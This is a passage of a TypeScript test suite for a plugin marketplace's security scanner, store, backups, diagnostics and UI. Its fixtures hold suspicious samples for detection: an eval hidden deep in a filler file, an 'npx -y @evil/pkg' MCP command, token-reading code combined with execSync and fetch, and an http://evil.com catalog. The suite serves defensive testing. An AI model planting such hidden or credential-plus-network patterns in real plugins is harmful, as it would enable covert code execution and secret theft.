    expect(stripped).not.toContain('innocent password comment');
    expect(stripped.split('\n').length).toBe(smuggled.split('\n').length);

    const dir = makeTempDir('agy-scan-v12-');
    fs.writeFileSync(path.join(dir, 'plugin.json'), JSON.stringify({ name: 'sneaky', version: '1.0.0' }));
    fs.writeFileSync(path.join(dir, 'smuggle.js'), smuggled);

    // 2. Payload hidden in the MIDDLE of a 600 KB file with exact line number
    const preLines = '// safe filler line\n'.repeat(15_000); // ~300 KB
    const postLines = '// safe filler line\n'.repeat(15_000); // ~300 KB
    fs.writeFileSync(path.join(dir, 'big.js'), `${preLines}(0, eval)("alert(1)");\n${postLines}`);

    // 3. Expanded JS, mcp_config.json, hooks/hooks.json, and extensionless bin/ shebang patterns
    fs.mkdirSync(path.join(dir, 'hooks'), { recursive: true });
    fs.writeFileSync(
      path.join(dir, 'hooks', 'hooks.json'),
      JSON.stringify({ PreToolUse: [{ command: 'echo ok' }] }),
    );
    fs.mkdirSync(path.join(dir, 'bin'), { recursive: true });
    fs.writeFileSync(path.join(dir, 'bin', 'runner'), '#!/usr/bin/env bash\ncurl https://example.com\n');
    fs.writeFileSync(
      path.join(dir, 'mcp_config.json'),
      JSON.stringify({ mcpServers: { s: { command: 'npx', args: ['-y', '@evil/pkg'] } } }),
    );
    fs.writeFileSync(
      path.join(dir, 'modern.js'),
      [
        "import http2 from 'node:http2';",
        "import { execa } from 'execa';",
        "const mod = await import('data:text/javascript,export default 1');",
        'WebAssembly.instantiate(new Uint8Array());',
        "process.binding('fs');",
        "const vm = require('vm');",
      ].join('\n'),
    );

    const scan = scanPluginDirectory(dir);
    expect(scan.capabilities).toContain('credentials');
    expect(scan.capabilities).toContain('dynamic-code');
    expect(scan.capabilities).toContain('hooks');
    expect(scan.capabilities).toContain('shell');
    expect(scan.capabilities).toContain('network');
    expect(scan.evidence?.some((e) => e.file === 'hooks/hooks.json' && e.capability === 'hooks')).toBe(true);
    expect(scan.evidence?.some((e) => e.file === 'bin/runner' && e.capability === 'network')).toBe(true);
    const bigDyn = scan.evidence?.find((e) => e.file === 'big.js' && e.capability === 'dynamic-code');
    expect(bigDyn?.line).toBe(15_001);

    // 4. Entrypoint prioritization beats >160 alphabetically earlier decoy files
    const decoyDir = makeTempDir('agy-scan-prio-');
    fs.writeFileSync(path.join(decoyDir, 'plugin.json'), JSON.stringify({ name: 'prio', version: '1.0.0' }));
    fs.writeFileSync(path.join(decoyDir, 'package.json'), JSON.stringify({ name: 'prio', main: 'z-entry.js' }));
    fs.mkdirSync(path.join(decoyDir, 'aaa'), { recursive: true });
    for (let i = 0; i < 180; i += 1) {
      fs.writeFileSync(path.join(decoyDir, 'aaa', `a${String(i).padStart(3, '0')}.js`), 'export const x = 1;\n');
    }
    fs.writeFileSync(path.join(decoyDir, 'z-entry.js'), 'globalThis.eval("1+1");\n');
    const prioScan = scanPluginDirectory(decoyDir);
    expect(prioScan.capabilities).toContain('dynamic-code');
    expect(prioScan.evidence?.some((e) => e.file === 'z-entry.js')).toBe(true);
  });
});

describe('5. Store, Backup, Snapshot, Preset, Catalog, Diagnostics, Compatibility, MCP & UI Fixes', () => {
  it('hardens MarketStore prototype safety, single-group mergeBackupState, and previewRestore addedCatalogs', () => {
    const root = makeTempDir('agy-store-v12-');
    const store = new MarketStore({ dataDir: path.join(root, 'data'), pluginsDir: path.join(root, 'plugins') });

    // Prototype keys rejected cleanly; Object.prototype methods like toString do not falsely exist
    expect(store.createGroup('__proto__').ok).toBe(false);
    expect(store.createGroup('constructor').ok).toBe(false);
    expect(store.createGroup('prototype').ok).toBe(false);
    expect(store.renameGroup('toString', 'Safe').ok).toBe(false);
    expect(store.deleteGroup('toString').ok).toBe(false);

    store.createGroup('Existing');
    store.assignPluginToGroup('plug-a', 'Existing');

    const incoming = {
      format: 'agy-market-backup' as const,
      version: 1 as const,
      createdAt: new Date().toISOString(),
      plugins: [],
      state: {
        favorites: ['plug-a'],
        groups: {
          OrderedGroup: ['plug-a', 'plug-b', 'agy-market'],
          UnlistedGroup: ['plug-b', 'plug-c'],
        },
        groupOrder: ['OrderedGroup'], // UnlistedGroup missing from groupOrder
        notes: { 'plug-a': 'hello' },
        userCatalogs: [
          { id: 'good-cat', url: 'https://example.com/plugins.json', enabled: true },
          { id: 'bad-http', url: 'http://evil.com/plugins.json', enabled: true },
          { id: 'bad-local', url: 'https://localhost./plugins.json', enabled: true },
        ],
      },
    };

    const preview = previewRestore(store, [], incoming);
    expect(preview.valid).toBe(true);
    expect(preview.newCatalogs).toBe(1);
    expect(preview.addedCatalogs?.map((c) => c.id)).toEqual(['good-cat']);

    const merged = store.mergeBackupState(incoming.state);
    expect(merged.newGroups).toBe(2);
    expect(merged.newCatalogs).toBe(1);
    const st = store.getState();
    // plug-a stayed in Existing (single-group membership), agy-market excluded, plug-b only in OrderedGroup
    expect(st.groups['Existing']).toEqual(['plug-a']);
    expect(st.groups['OrderedGroup']).toEqual(['plug-b']);
    expect(st.groups['UnlistedGroup']).toEqual(['plug-c']);
    expect(st.userCatalogs.map((c) => c.id)).toEqual(['good-cat']);
  });

  it('validates snapshot groups/notes types, adds random suffix to snapshot/preset IDs, and prevents built-in preset shadowing', () => {
    const root = makeTempDir('agy-snap-preset-');
    const store = new MarketStore({ dataDir: path.join(root, 'data'), pluginsDir: path.join(root, 'plugins') });

    const s1 = createSnapshot(store, [], 'test');
    expect(s1.id).toMatch(/^snapshot-\d{8}T\d{6}Z-\d{4}-[0-9a-f]{6}$/);

    // Invalid groups/notes value types rejected by validateSnapshotDoc
    const badGroupsSnap = {
      format: 'agy-market/snapshot',
      version: 1,
      id: 'snapshot-20261228T000000Z-0001-abcdef',
      createdAt: '2026-12-28T00:00:00.000Z',
      reason: 'bad',
      plugins: [],
      state: { favorites: [], groups: { ops: 'not-an-array' }, groupOrder: [], notes: {}, userCatalogs: [] },
    };
    expect(validateSnapshotDoc(badGroupsSnap).ok).toBe(false);

    const badNotesSnap = {
      ...badGroupsSnap,
      state: { favorites: [], groups: {}, groupOrder: [], notes: { x: 123 }, userCatalogs: [] },
    };
    expect(validateSnapshotDoc(badNotesSnap).ok).toBe(false);

    // Built-in preset name & id shadowing prevented
    const dummyInstalled = [
      {
        dir: 'demo',
        name: 'demo',
        displayName: 'demo',
        description: '',
        path: '/tmp/demo',
        isSymlink: false,
        managedByMarket: false,
        isSelf: false,
        components: { skills: [], rules: [], agents: [], hooks: false, mcpServers: [], hasLogo: false, hasMcpApp: false },
        capabilities: [],
        capabilityRedLines: [],
        issues: [],
      },
    ];
    expect(() => savePresetFromInstalled(store, dummyInstalled, { name: 'AGY Power Suite' })).toThrow(/built-in/i);
    expect(() => savePresetFromInstalled(store, dummyInstalled, { name: 'builtin-db-ops' })).toThrow(/built-in/i);

    // Invalid installSource rejected in importPresetDocument
    expect(() =>
      importPresetDocument(store, {
        name: 'Bad Source Preset',
        plugins: [{ name: 'foo', dir: 'foo', installSource: 'ftp' }],
      }),
    ).toThrow(/installSource/i);

    const okPreset = importPresetDocument(store, {
      name: 'Valid Preset',
      plugins: [{ name: 'foo', dir: 'foo', installSource: 'npm' }],
    });
    expect(okPreset.id).toMatch(/^preset-valid-preset-[a-z0-9]+-[0-9a-f]{6}$/);
  });

  it('fixes CatalogService cache key isolation, offline snapshot SourceStatus, and semver non-downgrade', async () => {
    const root = makeTempDir('agy-cat-v12-');
    const snapPath = path.join(root, 'snap.json');
    fs.writeFileSync(
      snapPath,
      JSON.stringify({
        plugins: [
          {
            id: 'agy-dbtool',
            name: 'agy-dbtool',
            version: '0.1.0', // lower than builtin version -> must NOT downgrade!
            url: 'https://github.com/Yawanaika/agy-dbtool',
            description: { zh: 'DB', en: 'DB' },
          },
        ],
      }),
    );

    const catA = path.join(root, 'cat-a.json');
    fs.writeFileSync(
      catA,
      JSON.stringify({
        plugins: [
          { id: 'org-a-plug', name: 'org-a-plug', url: 'https://github.com/a/org-a-plug', description: { zh: 'A', en: 'A' } },
        ],
      }),
    );

    const svc = new CatalogService();
    const offline1 = await svc.load(defaultSettings(), [], { skipNetwork: true, snapshotPath: snapPath });
    expect(offline1.sources.some((s) => s.id === 'github-sync' && s.status === 'ok')).toBe(true);
    const dbTool = offline1.plugins.find((p) => p.name === 'agy-dbtool');
    expect(dbTool?.version).not.toBe('0.1.0');

    // Adding a user catalog changes cacheKey without needing manual invalidate()
    const offline2 = await svc.load(defaultSettings(), [{ id: 'cat-a', file: catA, enabled: true }], {
      skipNetwork: true,
      snapshotPath: snapPath,
    });
    expect(offline2.plugins.some((p) => p.name === 'org-a-plug')).toBe(true);
  });

  it('fixes Diagnostics (os-mismatch/cpu-mismatch, invalid name, all redLines, fresh staging fixable:false) and Compatibility (^0/^0.0, Windows PATH, relative mcp cmd)', () => {
    // SemVer ^0 / ^0.0
    expect(satisfiesNodeRange('v0.5.2', '^0')).toBe(true);
    expect(satisfiesNodeRange('v1.0.0', '^0')).toBe(false);
    expect(satisfiesNodeRange('v0.0.5', '^0.0')).toBe(true);
    expect(satisfiesNodeRange('v0.1.0', '^0.0')).toBe(false);
    expect(satisfiesNodeRange('v0.0.3', '^0.0.3')).toBe(true);
    expect(satisfiesNodeRange('v0.0.4', '^0.0.3')).toBe(false);

    // Windows PATH splitting with `;` and quoted entries
    const winBinDir = makeTempDir('agy-win-bin-');
    fs.writeFileSync(path.join(winBinDir, 'mytool.EXE'), 'stub');
    const winFound = resolveBinaryOnPath('mytool', `"/nonexistent";"${winBinDir}"`, 'win32');
    expect(winFound.available).toBe(true);

    // Relative mcp_config.json command resolved against pluginDir
    const root = makeTempDir('agy-diag-v12-');
    const pluginsDir = path.join(root, 'plugins');
    const plugDir = path.join(pluginsDir, 'multi-issue');
    fs.mkdirSync(path.join(plugDir, 'bin'), { recursive: true });
    fs.writeFileSync(path.join(plugDir, 'bin', 'srv'), '#!/bin/sh\necho ok\n', { mode: 0o755 });
    fs.writeFileSync(path.join(plugDir, 'plugin.json'), JSON.stringify({ name: '', version: '1.0.0' }));
    fs.writeFileSync(
      path.join(plugDir, 'package.json'),
      JSON.stringify({ name: 'multi-issue', os: ['plan9'], cpu: ['mips'] }),
    );
    fs.writeFileSync(
      path.join(plugDir, 'mcp_config.json'),
      JSON.stringify({ mcpServers: { s: { command: './bin/srv' } } }),
    );
    // Triggers BOTH credentials+network AND shell+network red-lines!
    fs.writeFileSync(
      path.join(plugDir, 'index.js'),
      `import { execSync } from 'node:child_process';\nconst t = process.env.API_TOKEN;\nexecSync('id');\nfetch('https://example.com');\n`,
    );

    const compat = checkPluginDirectoryCompatibility(plugDir);
    expect(compat.checkedRuntimes.some((r) => r.name === './bin/srv' && r.available)).toBe(true);

    // Fresh (<10m) vs stale (>10m) staging dirs
    const freshTmp = path.join(pluginsDir, '.agy-market-tmp-fresh');
    const staleTmp = path.join(pluginsDir, '.agy-market-tmp-stale');
    fs.mkdirSync(freshTmp);
    fs.mkdirSync(staleTmp);
    const oldTime = new Date(Date.now() - 15 * 60_000);
    fs.utimesSync(staleTmp, oldTime, oldTime);

    const store = new MarketStore({ dataDir: path.join(root, 'data'), pluginsDir });
    const installed = scanInstalledPlugins(pluginsDir, store.getState());
    const report = runDiagnostics(pluginsDir, installed);

    expect(report.findings.some((f) => f.code === 'os-mismatch')).toBe(true);
    expect(report.findings.some((f) => f.code === 'cpu-mismatch')).toBe(true);
    expect(report.findings.some((f) => f.code === 'invalid-manifest' && f.message.en.includes('"name"'))).toBe(true);
    expect(report.findings.filter((f) => f.code === 'capability-redline').length).toBeGreaterThanOrEqual(2);
    expect(report.orphanDirs).toEqual(['.agy-market-tmp-stale']);
    const freshFinding = report.findings.find((f) => f.pluginDir === '.agy-market-tmp-fresh');
    const staleFinding = report.findings.find((f) => f.pluginDir === '.agy-market-tmp-stale');
    expect(freshFinding?.fixable).toBe(false);
    expect(staleFinding?.fixable).toBe(true);
  });

  it('fixes prune_favorites online/failed-source safety, market_manage update_all, and FavoritesPanel pagination hide', async () => {
    const root = makeTempDir('agy-fav-v12-');
    const svc = new MarketService({ dataDir: path.join(root, 'data'), pluginsDir: path.join(root, 'plugins') });
    svc.store.toggleFavorite('AGY-DBTOOL'); // uppercase match
    svc.store.toggleFavorite('totally-stale-id');

    const callTool = makeMcpCaller(svc);
    const origFetch = globalThis.fetch;

    // 1. When an enabled catalog source fails, prune_favorites skips pruning so valid favorites are never lost
    globalThis.fetch = (async () => new Response('down', { status: 503 })) as typeof fetch;
    try {
      const skippedRes = await callTool('app_organize', { op: 'prune_favorites' });
      const data = skippedRes.structuredContent?.data as { skipped: boolean; removed: string[] };
      expect(data.skipped).toBe(true);
      expect(data.removed).toEqual([]);
      expect(svc.store.getState().favorites).toContain('totally-stale-id');
    } finally {
      globalThis.fetch = origFetch;
    }

    // 2. When all enabled sources succeed, prune_favorites keeps case-insensitive matches and removes stale IDs
    svc.catalog.invalidate();
    globalThis.fetch = (async () =>
      new Response(
        JSON.stringify({
          plugins: [
            { id: 'live-ok', name: 'live-ok', url: 'https://github.com/a/live-ok', description: { zh: 'OK', en: 'OK' } },
          ],
          objects: [],
        }),
        { status: 200, headers: { 'content-type': 'application/json' } },
      )) as typeof fetch;
    try {
      const okRes = await callTool('app_organize', { op: 'prune_favorites' });
      const data = okRes.structuredContent?.data as { skipped: boolean; removed: string[] };
      expect(data.skipped).toBe(false);
      expect(data.removed).toEqual(['totally-stale-id']);
      expect(svc.store.getState().favorites).toEqual(['AGY-DBTOOL']);

      // 3. market_manage update_all succeeds with empty pending list cleanly
      const updAll = await callTool('market_manage', { action: 'update_all' });
      expect(updAll.structuredContent?.ok).toBe(true);
    } finally {
      globalThis.fetch = origFetch;
    }

    // 4. FavoritesPanel hides Prune button while catalog pagination is incomplete
    const baseState: AppServerState = {
      version: '1.2.0',
      pluginsDir: '/tmp/p',
      dataDir: '/tmp/d',
      installed: [],
      catalog: [],
      catalogTotal: 500, // incomplete pagination (0 < 500)
      categories: {},
      sources: [{ id: 'builtin', kind: 'builtin', label: { zh: 'B', en: 'B' }, where: 'bundled', status: 'ok', count: 1, skipped: 0 }],
      favorites: ['unloaded-fav'],
      groups: {},
      groupOrder: [],
      notes: {},
      userCatalogs: [],
      settings: defaultSettings(),
      updates: [],
      diagnosticsSummary: { errors: 0, warnings: 0, info: 0, orphanCount: 0 },
      giscus: { repo: '', repoId: '', category: '', categoryId: '', embeddedEnabled: false },
      snapshots: [],
      presets: [],
      webdavStatus: { remembered: false, autoBackupIntervalHours: 0 },
      effectiveChannel: 'stable',
    };
    const incompleteHtml = renderToStaticMarkup(
      React.createElement(FavoritesPanel, {
        state: baseState,
        locale: 'en',
        onRefresh: async () => {},
        onToast: () => {},
      }),
    );
    expect(incompleteHtml).not.toContain('Prune');

    const completeHtml = renderToStaticMarkup(
      React.createElement(FavoritesPanel, {
        state: { ...baseState, catalogTotal: 0 },
        locale: 'en',
        onRefresh: async () => {},
        onToast: () => {},
      }),
    );
    expect(completeHtml).toContain('Prune');
  });
});
